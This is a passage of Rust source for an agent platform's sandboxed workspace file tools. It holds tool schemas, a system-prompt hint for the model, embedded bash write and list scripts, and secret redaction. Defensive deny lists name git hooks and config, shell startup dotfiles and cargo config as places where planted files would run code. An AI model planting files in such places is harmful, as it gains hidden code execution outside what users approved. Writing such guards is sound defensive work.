//! Native sandboxed workspace file tools (`list_files`, `search_files`, `read_file`, `write_file`, `edit_file`).
//!
//! Security & reliability invariants:
//! - Coupled to `ShellExecConfig` (`KREWOS_SHELL_EXEC=1`): runs strictly inside `<workspace_root>/<agent_id>`
//!   under the acting agent's sandbox UID/GID (`SandboxIdentity::SwitchTo` in containers without
//!   `CAP_DAC_OVERRIDE`, `SandboxIdentity::Inherit` in non-root local runs/tests).
//! - Normalizes harmless self-workspace prefixes (`/workspace/<agent_id>/`, `<workspace_root>/<agent_id>/`,
//!   `~/`, `./`) while rejecting `..`, symlinks (`symlink_metadata` at every level), and binary files.
//! - Scrubs all returned file contents, search hits, and edit diagnostics through `VaultRedactor`,
//!   forbids reading/mutating Vault-materialized `secret_paths`, and blocks accidental clobbering
//!   with literal `[REDACTED:<NAME>]` placeholders.
//! - Validates `.agents/skills/<slug>/SKILL.md` frontmatter before writing to disk.

use std::collections::BTreeSet;
use std::fs;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};

use serde::Serialize;
use serde_json::{Value, json};

use crate::shell_exec::{
    AgentWorkdir, SHELL_EXEC_WORKSPACE_DEFAULT, SandboxIdentity, ShellExecConfig,
};
use crate::skills::validate_workspace_skill_write;
use crate::vault::{ResolvedVaultSecret, VaultRedactor};
#[cfg(unix)]
use crate::workspace::WORKSPACE_SANDBOX_OP_TIMEOUT;
use crate::workspace::{
    WORKSPACE_MAX_DEPTH, WorkspaceOpError, WorkspaceRelPath, modified_unix_seconds_str,
    open_workspace_regular_file, read_workspace_file_bounded, secret_paths_from_resolved_secrets,
    verify_workspace_and_agent_root,
};
use crate::workspace_edit::{
    ClosestMatchHint, DecodedTextFile, EDIT_FILE_MAX_EDITS, EditApplyError, EditOperation,
    LIST_FILES_MAX_ENTRIES, MatchTier, READ_FILE_DEFAULT_MAX_LINES, READ_FILE_HARD_MAX_LINES,
    SEARCH_FILES_DEFAULT_MAX_RESULTS, SEARCH_FILES_HARD_MAX_RESULTS, TextDecodeError,
    WORKSPACE_TEXT_MAX_BYTES, apply_edits, compute_file_rev, find_introduced_redacted_placeholder,
    normalize_newlines, read_numbered_slice, split_logical_lines,
};

pub const LIST_FILES_TOOL_NAME: &str = "list_files";
pub const SEARCH_FILES_TOOL_NAME: &str = "search_files";
pub const READ_FILE_TOOL_NAME: &str = "read_file";
pub const WRITE_FILE_TOOL_NAME: &str = "write_file";
pub const EDIT_FILE_TOOL_NAME: &str = "edit_file";
pub const LSP_TOOL_NAME: &str = "lsp";

/// All built-in native workspace tool names.
pub const WORKSPACE_TOOL_NAMES: [&str; 6] = [
    LIST_FILES_TOOL_NAME,
    SEARCH_FILES_TOOL_NAME,
    READ_FILE_TOOL_NAME,
    WRITE_FILE_TOOL_NAME,
    EDIT_FILE_TOOL_NAME,
    LSP_TOOL_NAME,
];

/// Audit token recorded in `tool_audit_log` for built-in workspace file tools.
pub const WORKSPACE_TOOLS_AUDIT_TOKEN: &str = "audit-workspace-tools";

/// Maximum number of distinct files accepted in one transactional `edit_file(files=[...])` call.
pub const EDIT_FILE_MAX_BATCH_FILES: usize = 20;

/// Maximum cumulative encoded bytes staged across all files in one `edit_file(files=[...])` call.
pub const EDIT_FILE_MAX_BATCH_BYTES: usize = 10 * 1024 * 1024;

/// Maximum length in bytes of a `search_files` query string.
pub const SEARCH_QUERY_MAX_BYTES: usize = 512;

/// Maximum length in bytes of a `search_files` glob filter pattern.
pub const SEARCH_GLOB_MAX_BYTES: usize = 256;

/// Compiled NFA/DFA memory ceiling for `search_files` regex and glob patterns.
const SEARCH_REGEX_SIZE_LIMIT: usize = 256 * 1024;

/// Maximum recursion depth accepted by `list_files(recursive: true)`.
pub const LIST_FILES_MAX_RECURSIVE_DEPTH: usize = 8;

/// Default recursion depth when `list_files(recursive: true)` omits `max_depth`.
pub const LIST_FILES_DEFAULT_RECURSIVE_DEPTH: usize = 3;

/// Maximum UTF-8 byte length of a single line preview in `search_files`.
const SEARCH_MATCH_LINE_MAX_BYTES: usize = 300;

/// Maximum files scanned during one `search_files` call.
const SEARCH_MAX_SCANNED_FILES: usize = 2_000;

/// Maximum directory entries visited during one `search_files` walk when `glob` filters candidates.
const SEARCH_MAX_VISITED_ENTRIES: usize = 32_768;

/// Dependency, build, and cache directories skipped during default recursive `list_files` and
/// `search_files` walks unless `path` explicitly targets or sits inside one of them.
const NOISY_DEPENDENCY_DIRS: &[&str] = &[
    "node_modules",
    ".venv",
    "venv",
    "target",
    "__pycache__",
    ".next",
    "dist",
    ".pytest_cache",
    ".mypy_cache",
    ".ruff_cache",
    ".tox",
];

#[cfg(unix)]
const WORKSPACE_LIST_DIR_MAX_STDOUT_BYTES: usize = 2 * 1024 * 1024;

/// System prompt guidance steering the model toward surgical file and semantic LSP tools over raw shell invocations.
pub const WORKSPACE_TOOLS_SYSTEM_HINT: &str = concat!(
    "You have native workspace tools (`list_files`, `search_files`, `read_file`, `write_file`, `edit_file`, `lsp`) ",
    "scoped to your persistent workspace directory. ",
    "Always prefer these native tools over `shell_exec` (`ls`, `find`, `grep`, `cat`, `sed`, `awk`, `echo`, heredocs) ",
    "whenever listing, searching, reading, creating, editing, or navigating workspace code (including `.agents/skills/<slug>/SKILL.md` ",
    "and skill companion files). ",
    "Use `lsp` (`definition`, `references`, `hover`, `symbols`, `diagnostics` with 1-indexed `line` and identifier `symbol`) for semantic code navigation, ",
    "use `search_files` (with optional `glob` and `regex`) and paginated `read_file` (`start_line` / `end_line`) to inspect relevant sections, ",
    "use `edit_file` (`old_text` / `new_text`, atomic single-file `edits[]`, or transactional multi-file `files[]` with all-or-nothing rollback) for surgical edits and multi-file refactorings, ",
    "and use `write_file` to create new files (pass `overwrite: true` only when intentionally replacing an entire file); ",
    "`write_file` and `edit_file` automatically surface compiler/type `diagnostics` errors when a language server is active."
);

#[cfg(unix)]
const BASH_PROGRAM: &str = "/bin/bash";
#[cfg(unix)]
const WORKSPACE_WRITE_ARGV0: &str = "krewos_workspace_write";
#[cfg(unix)]
const WORKSPACE_WRITE_PATH: &str = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin";

/// Positional-argument sandboxed atomic writer (`$1` = `agent_root`, `$2` = `overwrite` `"0"|"1"`,
/// `$3..$N` = validated path segments). Creates missing parent directories with mode `2770`,
/// rejects symlinks at every level, writes a `0660` temporary sibling, and links/renames atomically.
#[cfg(unix)]
const SCRIPT_ATOMIC_WRITE_FILE: &str = concat!(
    "umask 0007; set -f; ",
    "root=\"$1\"; overwrite=\"$2\"; shift 2; ",
    "[ \"$#\" -ge 1 ] || exit 3; ",
    "if [ -L \"$root\" ] || [ ! -d \"$root\" ]; then exit 3; fi; ",
    "cur=\"$root\"; ",
    "while [ \"$#\" -gt 1 ]; do ",
    "cur=\"$cur/$1\"; ",
    "if [ -L \"$cur\" ]; then exit 3; fi; ",
    "if [ ! -e \"$cur\" ]; then ",
    "mkdir -m 2770 -- \"$cur\" || exit 5; ",
    "chmod 2770 -- \"$cur\" 2>/dev/null || true; ",
    "elif [ ! -d \"$cur\" ]; then exit 3; fi; ",
    "shift; ",
    "done; ",
    "target=\"$cur/$1\"; ",
    "if [ -L \"$target\" ]; then exit 3; fi; ",
    "if [ -d \"$target\" ]; then exit 7; fi; ",
    "if [ \"$overwrite\" = \"0\" ] && [ -e \"$target\" ]; then exit 8; fi; ",
    "rand=$(od -An -N16 -tx1 /dev/urandom 2>/dev/null | tr -d ' \\n') || exit 5; ",
    "[ -n \"$rand\" ] || exit 5; ",
    "tmp=\"$cur/.krewos-write-$$-$rand.tmp\"; ",
    "(set -C; cat > \"$tmp\") || { rm -f -- \"$tmp\" 2>/dev/null; exit 5; }; ",
    "chmod 0660 -- \"$tmp\" || { rm -f -- \"$tmp\" 2>/dev/null; exit 5; }; ",
    "if [ \"$overwrite\" = \"0\" ]; then ",
    "ln -- \"$tmp\" \"$target\" 2>/dev/null && rm -f -- \"$tmp\" || { rm -f -- \"$tmp\" 2>/dev/null; exit 8; }; ",
    "else ",
    "mv -f -- \"$tmp\" \"$target\" || { rm -f -- \"$tmp\" 2>/dev/null; exit 5; }; ",
    "fi"
);

/// Positional-argument sandboxed regular-file unlinker used exclusively during Phase 2 rollback
/// of newly created files (`$1` = `agent_root`, `$2..$N` = validated path segments). Rejects
/// symlinks at every ancestor and refuses to remove directories.
#[cfg(unix)]
const SCRIPT_ATOMIC_UNLINK_FILE: &str = concat!(
    "set -f; ",
    "root=\"$1\"; shift; ",
    "[ \"$#\" -ge 1 ] || exit 3; ",
    "if [ -L \"$root\" ] || [ ! -d \"$root\" ]; then exit 3; fi; ",
    "cur=\"$root\"; ",
    "while [ \"$#\" -gt 1 ]; do ",
    "cur=\"$cur/$1\"; ",
    "if [ -L \"$cur\" ] || [ ! -d \"$cur\" ]; then exit 3; fi; ",
    "shift; ",
    "done; ",
    "target=\"$cur/$1\"; ",
    "if [ -L \"$target\" ] || [ -d \"$target\" ]; then exit 3; fi; ",
    "if [ -f \"$target\" ]; then rm -f -- \"$target\" || exit 5; fi"
);

/// Read-only positional-argument directory reader (`$1` = `agent_root`, `$2..$N` = validated path
/// segments) executed strictly as `<agent_uid>:<agent_uid>` when an agent-owned `0700` directory
/// (e.g. `.ssh`) cannot be traversed in-process without `CAP_DAC_OVERRIDE`. Never calls `chmod`.
#[cfg(unix)]
const SCRIPT_LIST_DIR: &str = concat!(
    "set -f; ",
    "root=\"${1%/}\"; shift; ",
    "if [ -L \"$root\" ]; then exit 3; fi; ",
    "if [ ! -e \"$root\" ]; then exit 4; fi; ",
    "if [ ! -d \"$root\" ]; then exit 3; fi; ",
    "cur=\"$root\"; ",
    "while [ \"$#\" -gt 0 ]; do ",
    "cur=\"$cur/$1\"; ",
    "if [ -L \"$cur\" ]; then exit 3; fi; ",
    "if [ ! -e \"$cur\" ]; then exit 4; fi; ",
    "if [ ! -d \"$cur\" ]; then exit 3; fi; ",
    "shift; ",
    "done; ",
    "if [ ! -r \"$cur\" ] || [ ! -x \"$cur\" ]; then exit 5; fi; ",
    "set +f; shopt -s nullglob dotglob; ",
    "for entry in \"$cur\"/*; do ",
    "name=\"${entry##*/}\"; ",
    "if [ \"$name\" = \".\" ] || [ \"$name\" = \"..\" ]; then continue; fi; ",
    "if [ -L \"$entry\" ]; then ",
    "printf 'symlink\\t0\\t\\t%s\\0' \"$name\"; ",
    "elif [ -d \"$entry\" ]; then ",
    "mt=$(stat -c '%Y' -- \"$entry\" 2>/dev/null || stat -f '%m' \"$entry\" 2>/dev/null || true); ",
    "printf 'dir\\t0\\t%s\\t%s\\0' \"$mt\" \"$name\"; ",
    "elif [ -f \"$entry\" ]; then ",
    "meta=$(stat -c '%s %Y' -- \"$entry\" 2>/dev/null || stat -f '%z %m' \"$entry\" 2>/dev/null) || continue; ",
    "sz=\"${meta%% *}\"; mt=\"${meta#* }\"; ",
    "printf 'file\\t%s\\t%s\\t%s\\0' \"$sz\" \"$mt\" \"$name\"; ",
    "fi; ",
    "done"
);

/// Returns `true` when `tool_name` is one of the 5 built-in workspace file tools.
pub fn is_workspace_tool_name(tool_name: &str) -> bool {
    WORKSPACE_TOOL_NAMES.contains(&tool_name)
}

/// OpenAI-compatible `tools[]` definitions for the 5 native workspace file tools.
pub fn workspace_tools_openai_wire() -> Vec<Value> {
    vec![
        json!({
            "type": "function",
            "function": {
                "name": LIST_FILES_TOOL_NAME,
                "description": "List files and directories inside your workspace (root by default, or a relative subdirectory).",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {
                            "type": "string",
                            "description": "Workspace-relative directory path (omit or `\"\"` for workspace root)."
                        },
                        "recursive": {
                            "type": "boolean",
                            "description": "When true, traverse subdirectories up to `max_depth` (default false)."
                        },
                        "max_depth": {
                            "type": "integer",
                            "description": format!("Maximum directory depth when `recursive` is true (default {LIST_FILES_DEFAULT_RECURSIVE_DEPTH}, max {LIST_FILES_MAX_RECURSIVE_DEPTH}; omit or 0 for default).")
                        },
                        "include_hidden": {
                            "type": "boolean",
                            "description": "Include dotfiles such as `.agents/skills` (default true)."
                        }
                    },
                    "required": [],
                    "additionalProperties": false
                }
            }
        }),
        json!({
            "type": "function",
            "function": {
                "name": SEARCH_FILES_TOOL_NAME,
                "description": "Search UTF-8 text files in your workspace for a literal substring or regular expression and return matching file paths with 1-indexed line numbers.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "query": {
                            "type": "string",
                            "description": "Non-empty literal search string (or regular expression when `regex` is true)."
                        },
                        "path": {
                            "type": "string",
                            "description": "Optional workspace-relative directory or single file to scope the search."
                        },
                        "glob": {
                            "type": "string",
                            "description": "Optional file glob filter (e.g. `*.rs`, `src/**/*.ts`, `*.{toml,md}`). Patterns without `/` match file basenames at any depth; patterns containing `/` (or leading `./` / `/`) match workspace-relative paths."
                        },
                        "regex": {
                            "type": "boolean",
                            "description": "Interpret `query` as a regular expression instead of a literal substring (default false)."
                        },
                        "case_sensitive": {
                            "type": "boolean",
                            "description": "Perform case-sensitive matching (default false)."
                        },
                        "max_results": {
                            "type": "integer",
                            "description": format!("Maximum matches to return (default {SEARCH_FILES_DEFAULT_MAX_RESULTS}, max {SEARCH_FILES_HARD_MAX_RESULTS}; omit or 0 for default).")
                        }
                    },
                    "required": ["query"],
                    "additionalProperties": false
                }
            }
        }),
        json!({
            "type": "function",
            "function": {
                "name": READ_FILE_TOOL_NAME,
                "description": "Read a UTF-8 text file from your workspace with 1-indexed line numbers and a short `rev` fingerprint.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {
                            "type": "string",
                            "description": "Workspace-relative path to the file."
                        },
                        "start_line": {
                            "type": "integer",
                            "description": "1-indexed first line to read (default 1; omit or 0 for 1)."
                        },
                        "end_line": {
                            "type": "integer",
                            "description": format!("1-indexed inclusive last line to read (default start_line + {}, max {} lines per call; omit or 0 for default window).", READ_FILE_DEFAULT_MAX_LINES - 1, READ_FILE_HARD_MAX_LINES)
                        }
                    },
                    "required": ["path"],
                    "additionalProperties": false
                }
            }
        }),
        json!({
            "type": "function",
            "function": {
                "name": WRITE_FILE_TOOL_NAME,
                "description": "Create a new UTF-8 text file in your workspace (creating parent directories automatically), or replace an existing file when `overwrite: true`.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {
                            "type": "string",
                            "description": "Workspace-relative path of the file to write."
                        },
                        "content": {
                            "type": "string",
                            "description": "Complete UTF-8 text content to write."
                        },
                        "overwrite": {
                            "type": "boolean",
                            "description": "Allow replacing an existing file (default false; prefer `edit_file` for partial modifications)."
                        },
                        "expected_rev": {
                            "type": "string",
                            "description": "Optional `rev` fingerprint from `read_file` to verify the file has not changed before overwriting."
                        }
                    },
                    "required": ["path", "content"],
                    "additionalProperties": false
                }
            }
        }),
        json!({
            "type": "function",
            "function": {
                "name": EDIT_FILE_TOOL_NAME,
                "description": "Surgically edit an existing UTF-8 text file (`path` + `old_text`/`new_text` or `edits`), or execute an all-or-nothing multi-file transaction via `files` (up to 20 files, supporting both surgical edits and file creation/replacement with automatic rollback and grouped LSP diagnostics). Preserves line endings and automatically handles trailing whitespace or uniform block indentation shifts when unique.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "path": {
                            "type": "string",
                            "description": "Workspace-relative path of the existing file to edit (single-file mode; omit or `\"\"` when using `files`)."
                        },
                        "old_text": {
                            "type": "string",
                            "description": "Exact snippet to find (single-file mode; omit or `\"\"` when using `edits` or `files`). Include 2-3 surrounding lines for uniqueness."
                        },
                        "new_text": {
                            "type": "string",
                            "description": "Replacement text for `old_text` (single-file mode; omit or `\"\"` when using `edits` or `files`)."
                        },
                        "replace_all": {
                            "type": "boolean",
                            "description": "Replace every exact occurrence of `old_text` in the file (default false)."
                        },
                        "edits": {
                            "type": "array",
                            "description": format!("Optional batch of up to {EDIT_FILE_MAX_EDITS} sequential edits applied atomically to the same file (single-file mode; omit or `[]` when using `old_text`/`new_text` or `files`)."),
                            "items": {
                                "type": "object",
                                "properties": {
                                    "old_text": {
                                        "type": "string",
                                        "description": "Snippet to locate."
                                    },
                                    "new_text": {
                                        "type": "string",
                                        "description": "Replacement text."
                                    },
                                    "replace_all": {
                                        "type": "boolean",
                                        "description": "Replace every exact occurrence (default false)."
                                    }
                                },
                                "required": ["old_text", "new_text"],
                                "additionalProperties": false
                            }
                        },
                        "expected_rev": {
                            "type": "string",
                            "description": "Optional `rev` fingerprint from `read_file` or a prior `edit_file` to guard against concurrent changes (single-file mode)."
                        },
                        "files": {
                            "type": "array",
                            "description": format!("Optional all-or-nothing transaction across 1..={EDIT_FILE_MAX_BATCH_FILES} distinct workspace files (omit or `[]` in single-file mode). Each entry either surgically edits an existing file (`old_text`+`new_text` or `edits`) or creates/replaces a file (`content` + optional `overwrite`)."),
                            "items": {
                                "type": "object",
                                "properties": {
                                    "path": {
                                        "type": "string",
                                        "description": "Distinct workspace-relative path for this file."
                                    },
                                    "expected_rev": {
                                        "type": "string",
                                        "description": "Optional `rev` fingerprint from `read_file` to verify the file has not changed."
                                    },
                                    "old_text": {
                                        "type": "string",
                                        "description": "Snippet to locate (surgical edit mode; omit or `\"\"` when using `edits` or `content`)."
                                    },
                                    "new_text": {
                                        "type": "string",
                                        "description": "Replacement text for `old_text` (surgical edit mode)."
                                    },
                                    "replace_all": {
                                        "type": "boolean",
                                        "description": "Replace every exact occurrence of `old_text` (default false)."
                                    },
                                    "edits": {
                                        "type": "array",
                                        "description": format!("Batch of up to {EDIT_FILE_MAX_EDITS} sequential edits applied to this file (surgical edit mode; omit or `[]` when using `old_text`/`new_text` or `content`)."),
                                        "items": {
                                            "type": "object",
                                            "properties": {
                                                "old_text": {
                                                    "type": "string",
                                                    "description": "Snippet to locate."
                                                },
                                                "new_text": {
                                                    "type": "string",
                                                    "description": "Replacement text."
                                                },
                                                "replace_all": {
                                                    "type": "boolean",
                                                    "description": "Replace every exact occurrence (default false)."
                                                }
                                            },
                                            "required": ["old_text", "new_text"],
                                            "additionalProperties": false
                                        }
                                    },
                                    "content": {
                                        "type": "string",
                                        "description": "Complete UTF-8 text content to create a new file or replace an existing file (write mode; omit or `\"\"` when using `old_text`/`new_text`/`edits`)."
                                    },
                                    "overwrite": {
                                        "type": "boolean",
                                        "description": "Allow replacing an existing file in `content` write mode (default false)."
                                    }
                                },
                                "required": ["path"],
                                "additionalProperties": false
                            }
                        }
                    },
                    "required": [],
                    "additionalProperties": false
                }
            }
        }),
        json!({
            "type": "function",
            "function": {
                "name": LSP_TOOL_NAME,
                "description": "Query a zero-conf Language Server Protocol (LSP) engine for semantic code intelligence (`definition`, `references`, `hover`, `symbols`, or `diagnostics`) on Python, TypeScript/JavaScript, Rust, Go, C/C++, and Bash files in your workspace.",
                "parameters": {
                    "type": "object",
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": ["definition", "references", "hover", "symbols", "diagnostics"],
                            "description": "LSP query to run: `definition` (jump to definition with ±5 line preview), `references` (find call sites in workspace), `hover` (type signature and docs), `symbols` (file outline via `path` or workspace symbol search via `query`), or `diagnostics` (errors and warnings on `path`)."
                        },
                        "path": {
                            "type": "string",
                            "description": "Workspace-relative file path (required for `definition`, `references`, `hover`, `diagnostics`, and file-outline `symbols`)."
                        },
                        "line": {
                            "type": "integer",
                            "description": "1-indexed line number matching `read_file` output (required for `definition`, `references`, `hover`)."
                        },
                        "symbol": {
                            "type": "string",
                            "description": "Identifier name on `line` (recommended for `definition`, `references`, `hover`: resolves exact UTF-16 column automatically with ±2 line tolerance)."
                        },
                        "column": {
                            "type": "integer",
                            "description": "Optional 1-indexed character column fallback when `symbol` is omitted (omit or 0 when using `symbol`)."
                        },
                        "query": {
                            "type": "string",
                            "description": "Symbol substring query for workspace-wide `symbols` search (omit to list document outline symbols of `path`)."
                        },
                        "include_warnings": {
                            "type": "boolean",
                            "description": "Include warnings/hints in `diagnostics` action output (default true)."
                        }
                    },
                    "required": ["action"],
                    "additionalProperties": false
                }
            }
        }),
    ]
}

/// Normalize a model-supplied workspace path, stripping harmless self-workspace prefixes
/// (`/workspace/<agent_id>/`, `<workspace_root>/<agent_id>/`, `~/`, `./`) before strict
/// component validation via [`WorkspaceRelPath::parse`].
pub fn normalize_agent_workspace_path(
    raw: &str,
    workspace_root: &Path,
    agent_id: &str,
    allow_root: bool,
) -> Result<WorkspaceRelPath, WorkspaceOpError> {
    let mut s = raw.trim();
    if s.is_empty() || s == "." || s == "./" || s == "~" || s == "~/" {
        return if allow_root {
            WorkspaceRelPath::parse("")
        } else {
            Err(WorkspaceOpError::InvalidPath(
                "file path cannot be empty".to_string(),
            ))
        };
    }

    let ws_root_clean = workspace_root
        .to_string_lossy()
        .replace('\\', "/")
        .trim_end_matches('/')
        .to_string();
    let actual_agent_prefix = format!("{ws_root_clean}/{agent_id}");
    let default_agent_prefix = format!("{SHELL_EXEC_WORKSPACE_DEFAULT}/{agent_id}");

    for prefix in [&actual_agent_prefix, &default_agent_prefix] {
        if s == prefix.as_str() {
            s = "";
            break;
        }
        if let Some(rest) = s.strip_prefix(prefix.as_str())
            && let Some(after_slash) = rest.strip_prefix('/')
        {
            s = after_slash;
            break;
        }
    }

    if let Some(after_tilde) = s.strip_prefix("~/") {
        s = after_tilde;
    }
    while let Some(after_dot) = s.strip_prefix("./") {
        s = after_dot;
    }
    if allow_root {
        s = s.trim_end_matches('/');
        if s == "." {
            s = "";
        }
    }

    let parsed = WorkspaceRelPath::parse(s)?;
    if !allow_root && parsed.is_root() {
        return Err(WorkspaceOpError::InvalidPath(
            "file path cannot be empty".to_string(),
        ));
    }
    Ok(parsed)
}

/// Returns `true` when `rel_path` targets `.git/hooks(...)` or `.git/config` at the workspace root
/// or inside any nested repository, preventing file tools from planting executable git hooks or
/// `core.sshCommand` / `core.fsmonitor` configuration overrides.
#[must_use]
pub fn is_protected_git_path(rel_path: &str) -> bool {
    let segs: Vec<&str> = rel_path
        .trim_matches('/')
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    for win in segs.windows(2) {
        if win[0].eq_ignore_ascii_case(".git")
            && (win[1].eq_ignore_ascii_case("hooks") || win[1].eq_ignore_ascii_case("config"))
        {
            return true;
        }
    }
    segs.len() == 3
        && segs[0].eq_ignore_ascii_case(".config")
        && segs[1].eq_ignore_ascii_case("git")
        && segs[2].eq_ignore_ascii_case("config")
}

/// Returns `true` when `rel_path` targets a shell or debugger startup dotfile at the workspace
/// `$HOME` root (e.g. `.bashrc`, `.bash_profile`, `.profile`, `.zshrc`, `.inputrc`, `.gdbinit`),
/// preventing unapproved `write_file`/`edit_file` mutations from executing code when a PTY opens.
#[must_use]
pub fn is_protected_shell_startup_path(rel_path: &str) -> bool {
    let segs: Vec<&str> = rel_path
        .trim_matches('/')
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    if segs.len() == 1 {
        let lower = segs[0].to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            ".bashrc"
                | ".bash_profile"
                | ".bash_login"
                | ".bash_logout"
                | ".profile"
                | ".zshrc"
                | ".zshenv"
                | ".zprofile"
                | ".zlogin"
                | ".zlogout"
                | ".inputrc"
                | ".shinit"
                | ".kshrc"
                | ".cshrc"
                | ".tcshrc"
                | ".gdbinit"
                | ".lldbinit"
        ) {
            return true;
        }
    }
    false
}

/// Returns `true` when `rel_path` targets `.cargo/config` or `.cargo/config.toml` at the workspace
/// root or inside any nested project directory, preventing unapproved file tools from planting
/// `rustc-wrapper`, custom linkers, or target runner executables.
#[must_use]
pub fn is_protected_cargo_config_path(rel_path: &str) -> bool {
    let segs: Vec<&str> = rel_path
        .trim_matches('/')
        .split('/')
        .filter(|s| !s.is_empty() && *s != ".")
        .collect();
    for win in segs.windows(2) {
        if win[0].eq_ignore_ascii_case(".cargo")
            && (win[1].eq_ignore_ascii_case("config") || win[1].eq_ignore_ascii_case("config.toml"))
        {
            return true;
        }
    }
    false
}

fn tool_err(code: &'static str, detail: impl Into<String>) -> (bool, Value) {
    (
        false,
        json!({
            "error": code,
            "detail": detail.into(),
        }),
    )
}

fn workspace_op_err_to_tool_result(err: WorkspaceOpError) -> (bool, Value) {
    let code = match &err {
        WorkspaceOpError::InvalidPath(_) => "invalid_path",
        WorkspaceOpError::NotFound(_) => "not_found",
        WorkspaceOpError::AlreadyExists(_) => "already_exists",
        WorkspaceOpError::IsADirectory(_) => "is_a_directory",
        WorkspaceOpError::Forbidden(_) => "secret_file_protected",
        WorkspaceOpError::TooLarge(_) => "file_too_large",
        WorkspaceOpError::Io(_) => "workspace_io",
    };
    tool_err(code, err.to_string())
}

fn text_decode_err_to_tool_result(err: TextDecodeError) -> (bool, Value) {
    let code = match err {
        TextDecodeError::TooLarge => "file_too_large",
        TextDecodeError::Binary => "binary_file_not_supported",
        TextDecodeError::InvalidUtf8 => "invalid_utf8",
    };
    tool_err(code, err.to_string())
}

fn is_internal_temp_name(name: &str) -> bool {
    name.starts_with(".krewos-")
}

#[derive(Debug, Clone, Serialize)]
struct ToolListEntry {
    path: String,
    kind: &'static str,
    size: u64,
    #[serde(skip_serializing_if = "Option::is_none")]
    modified_at: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
struct ToolSearchMatch {
    path: String,
    line: usize,
    text: String,
}

/// Maximum bytes captured per `before_content` / `after_content` snapshot in `workspace_edit_journal`.
pub const WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES: usize = 256 * 1024;

/// Raw before/after mutation captured on disk during `write_file` or `edit_file` (before Vault scrubbing).
#[derive(Debug, Clone)]
pub struct CapturedWorkspaceMutation {
    pub path: String,
    pub existed_before: bool,
    pub before_oversized: bool,
    pub before_bytes: Option<Vec<u8>>,
    pub after_bytes: Vec<u8>,
    pub after_rev: String,
}

/// Error returned when reverting a `workspace_edit_journal` entry on disk.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WorkspaceRevertError {
    InvalidAgent,
    InvalidPath(String),
    AlreadyReverted,
    NotReversible,
    ConflictRevMismatch {
        expected_rev: String,
        actual_rev: Option<String>,
    },
    Io(String),
}

/// Convert a [`CapturedWorkspaceMutation`] into a `VaultRedactor`-scrubbed [`crate::permissions::NewWorkspaceEditJournalEntry`].
#[must_use]
pub fn build_scrubbed_journal_entry(
    mutation: &CapturedWorkspaceMutation,
    turn_id: Option<String>,
    thread_id: Option<String>,
    call_id: &str,
    agent_id: &str,
    tool_name: &str,
    redactor: &VaultRedactor,
) -> crate::permissions::NewWorkspaceEditJournalEntry {
    let raw_before_str = if mutation.existed_before && !mutation.before_oversized {
        mutation
            .before_bytes
            .as_deref()
            .filter(|b| b.len() <= WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES)
            .and_then(|b| std::str::from_utf8(b).ok())
    } else {
        None
    };
    let full_before_for_diff = if mutation.existed_before {
        mutation
            .before_bytes
            .as_deref()
            .and_then(|b| std::str::from_utf8(b).ok())
            .unwrap_or("")
    } else {
        ""
    };
    let raw_after_str = (mutation.after_bytes.len() <= WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES)
        .then(|| std::str::from_utf8(&mutation.after_bytes).ok())
        .flatten();

    let (added_lines, removed_lines) = count_line_diff(
        full_before_for_diff,
        std::str::from_utf8(&mutation.after_bytes).unwrap_or(""),
    );

    let (before_content, reversible) = if !mutation.existed_before {
        (None, true)
    } else if let Some(raw_b) = raw_before_str {
        if redactor.is_empty() {
            (Some(raw_b.to_string()), true)
        } else {
            let clean_b = redactor.redact_text(raw_b);
            let secret_was_redacted = clean_b != raw_b;
            (Some(clean_b), !secret_was_redacted)
        }
    } else {
        (None, false)
    };

    let after_content = raw_after_str.map(|raw_a| {
        if redactor.is_empty() {
            raw_a.to_string()
        } else {
            redactor.redact_text(raw_a)
        }
    });

    crate::permissions::NewWorkspaceEditJournalEntry {
        turn_id,
        thread_id,
        call_id: call_id.to_string(),
        agent_id: agent_id.to_string(),
        tool_name: tool_name.to_string(),
        path: mutation.path.clone(),
        existed_before: mutation.existed_before,
        before_content,
        after_content,
        added_lines,
        removed_lines,
        after_rev: mutation.after_rev.clone(),
        reversible,
    }
}

/// Count `(added_lines, removed_lines)` between two UTF-8 strings in bounded time & memory.
#[must_use]
pub fn count_line_diff(before: &str, after: &str) -> (u32, u32) {
    let b_lines: Vec<&str> = before.lines().collect();
    let a_lines: Vec<&str> = after.lines().collect();
    let mut prefix = 0usize;
    while prefix < b_lines.len() && prefix < a_lines.len() && b_lines[prefix] == a_lines[prefix] {
        prefix += 1;
    }
    let mut b_end = b_lines.len();
    let mut a_end = a_lines.len();
    while b_end > prefix && a_end > prefix && b_lines[b_end - 1] == a_lines[a_end - 1] {
        b_end -= 1;
        a_end -= 1;
    }
    let b_mid = &b_lines[prefix..b_end];
    let a_mid = &a_lines[prefix..a_end];
    if b_mid.is_empty() && a_mid.is_empty() {
        return (0, 0);
    }
    if b_mid.is_empty() {
        return (u32::try_from(a_mid.len()).unwrap_or(u32::MAX), 0);
    }
    if a_mid.is_empty() {
        return (0, u32::try_from(b_mid.len()).unwrap_or(u32::MAX));
    }
    if b_mid.len().saturating_mul(a_mid.len()) <= 250_000 {
        // Exact LCS on changed middle slice
        let mut prev = vec![0usize; a_mid.len() + 1];
        let mut curr = vec![0usize; a_mid.len() + 1];
        for &bl in b_mid {
            for (j, &al) in a_mid.iter().enumerate() {
                curr[j + 1] = if bl == al {
                    prev[j] + 1
                } else {
                    prev[j + 1].max(curr[j])
                };
            }
            std::mem::swap(&mut prev, &mut curr);
        }
        let common = prev[a_mid.len()];
        let removed = b_mid.len().saturating_sub(common);
        let added = a_mid.len().saturating_sub(common);
        (
            u32::try_from(added).unwrap_or(u32::MAX),
            u32::try_from(removed).unwrap_or(u32::MAX),
        )
    } else {
        (
